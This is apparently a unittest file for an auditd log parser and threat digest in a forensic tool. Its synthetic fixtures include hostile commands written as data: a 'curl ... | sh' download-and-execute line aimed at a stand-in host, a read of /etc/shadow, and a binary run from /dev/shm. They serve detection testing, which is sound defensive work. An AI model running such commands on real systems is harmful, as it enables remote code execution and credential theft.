"""Linux auditd log parser and rule digest on SYNTHETIC lines (tests/fixtures/auditfix.py), in the documented RAW format. No ausearch oracle."""
import collections
import hashlib
import os
import re
import sys
import unittest
from pathlib import Path

sys.path[:0] = [str(Path(__file__).resolve().parents[1] / "fixtures"), str(Path(__file__).resolve().parents[2] / "packages" / "core")]
import auditfix as A  # noqa: E402
from argus_core.engine import auditd_rules as AR  # noqa: E402
from argus_core.engine.classify import classify_head  # noqa: E402
from argus_core.engine.parsers import auditlog as AL  # noqa: E402

T = 1733000000


class Parse(unittest.TestCase):
    def test_execve_event_is_grouped_and_decoded(self):
        p = AL.parse(A.log(A.syscall_exec(f"{T}.250", 101, "/usr/bin/bash", ["bash", "-c", "echo hi there"])).decode())
        self.assertEqual((len(p["events"]), p["unmatched_lines"], p["types"]["EXECVE"]), (1, 0, 1))
        e = p["events"][0]
        self.assertEqual((e["type"], e["syscall"], e["exe"], e["argv"], e["proctitle"], e["time"], e["line"]),
                         ("SYSCALL", "59", "/usr/bin/bash", "bash -c echo hi there", "bash -c echo hi there", "2024-11-30T20:53:20.250Z", 1))
        self.assertEqual(e["types"], ["SYSCALL", "EXECVE", "CWD", "PATH", "PROCTITLE"])

    def test_user_space_records(self):
        p = AL.parse(A.log(A.user(f"{T}.001", 5, "USER_AUTH", "root", "93.184.216.34", "failed"), A.user_cmd(f"{T}.002", 6, "/bin/cat /etc/shadow"),
                           ["garbage line", "type=SYSCALL msg=audit(12:1): bad"]).decode())
        a, c = p["events"]
        self.assertEqual((a["type"], a["acct"], a["addr"], a["res"], a["exe"], a["op"]), ("USER_AUTH", "root", "93.184.216.34", "failed", "/usr/sbin/sshd", "PAM:authentication"))
        self.assertEqual((c["type"], c["cmd"], c["auid"]), ("USER_CMD", "/bin/cat /etc/shadow", "1000"))
        self.assertEqual(p["unmatched_lines"], 2)

    def test_syscall_args_are_not_hex_decoded(self):
        self.assertEqual(AL.fields("a0=10 a1=41", "SYSCALL"), {"a0": "10", "a1": "41"})
        self.assertEqual(AL.fields("a0=41 a1=\"x y\"", "EXECVE"), {"a0": "A", "a1": "x y"})
        self.assertEqual(AL.fields("x=1 \x1dUID=\"root\""), {"x": "1"})

    def test_detect_and_classify(self):
        data = A.log(A.user(f"{T}.001", 5, "USER_LOGIN", "root", "10.0.0.1", "success"), A.user_cmd(f"{T}.002", 6, "id"))
        self.assertTrue(AL.detect(data))
        self.assertEqual(classify_head(data[:2048], len(data))["evidence_type"], "linux_audit_log")
        self.assertFalse(AL.detect(b"type=x\nhello\n"))


class Digest(unittest.TestCase):
    def test_rule_inputs(self):
        lines = [A.user(f"{T + i}.000", 10 + i, "USER_AUTH", "root", "93.184.216.34", "failed") for i in range(6)]
        lines += [A.user(f"{T + 10}.000", 30, "USER_LOGIN", "admin", "93.184.216.34", "success", op="login", terminal="sshd"),
                  A.syscall_exec(f"{T + 20}.000", 40, "/dev/shm/.x", ["/dev/shm/.x", "-c", "93.184.216.34"]),
                  A.syscall_exec(f"{T + 21}.000", 41, "/usr/bin/bash", ["bash", "-c", "curl http://x.example/p?tok=SECRET | sh"]),
                  A.user(f"{T + 22}.000", 42, "ADD_USER", "svc", "?", "success", exe="/usr/sbin/useradd", op="adding user", terminal="pts/0"),
                  A.config_change(f"{T + 23}.000", 43, 'op=remove_rule key="exec" list=4 res=1'),
                  A.user_cmd(f"{T + 24}.000", 44, "/usr/bin/id")]
        d = AR.digest(AL.parse(A.log(*lines).decode()))
        self.assertEqual((d["failed_logins"][0]["count"], d["logins"][0]["failures_before"]), (6, 6))
        self.assertEqual(d["writable_exe"][0]["exe"], "/dev/shm/.x")
        self.assertEqual({c["class"] for c in d["command_classes"]}, {"download_and_execute"})
        self.assertEqual([x["type"] for x in d["accounts"]], ["ADD_USER"])
        self.assertEqual(len(d["tampering"]), 1)
        self.assertNotIn("SECRET", str(d))
        kinds = [x["kind"] for x in d["timeline"]]
        self.assertEqual(kinds, ["linux.audit_login", "linux.audit_command", "linux.audit_account_change", "linux.audit_tampering", "linux.audit_command"])

    def test_quiet_log(self):
        lines = [A.user(f"{T}.000", 1, "USER_LOGIN", "alice", "10.0.0.8", "success", op="login", terminal="sshd"),
                 A.syscall_exec(f"{T + 1}.000", 2, "/usr/bin/ls", ["ls", "-la"]), A.user_cmd(f"{T + 2}.000", 3, "/usr/bin/apt update")]
        d = AR.digest(AL.parse(A.log(*lines).decode()))
        self.assertEqual((d["failed_logins"], d["writable_exe"], d["command_classes"], d["tampering"], d["accounts"]), ([], [], [], [], []))


SAMPLE = os.environ.get("ARGUS_AUDIT_SAMPLE")
SHA = "5585901ca302a096dbf70ca344542bfbbecc0cb06898c6e16a25306a8387de80"


@unittest.skipUnless(SAMPLE, "set ARGUS_AUDIT_SAMPLE to the elastic/beats filebeat auditd test file audit-rhel7.log (Apache-2.0)")
class Reference(unittest.TestCase):
    """A real RHEL 7 audit.log published as test data. Record and event counts are checked against an independent regular-expression count of the
    same file; the rule-input numbers were reviewed by hand (auditctl -D twice, remove_rule records, auditd stopped). Not an ausearch oracle."""
    def test_rhel7(self):
        raw = Path(SAMPLE).read_bytes()
        self.assertEqual(hashlib.sha256(raw).hexdigest(), SHA)
        t = raw.decode("utf-8", "replace")
        p = AL.parse(t)
        self.assertEqual((p["lines"], len(p["events"]), p["unmatched_lines"]), (2447, 903, 119))   # the 119 are binary UNKNOWN[1329] records
        self.assertEqual(len(p["events"]), len(set(re.findall(r"msg=audit\((\d+\.\d+:\d+)\)", t))))
        self.assertEqual(collections.Counter(p["types"]), collections.Counter(re.findall(r"^(?:node=\S+ )?type=(\w+) msg=audit\(", t, re.M)))
        d = AR.digest(p)
        self.assertEqual((len(d["tampering"]), len(d["accounts"]), len(d["logins"]), d["failed_logins"]), (7, 13, 4, []))
        self.assertEqual(sorted((c["class"], c["count"]) for c in d["command_classes"]), [("defense_evasion", 8), ("persistence_edit", 1)])
        self.assertEqual(d["tampering"][0]["detail"], "auditctl -D")


if __name__ == "__main__":
    unittest.main()
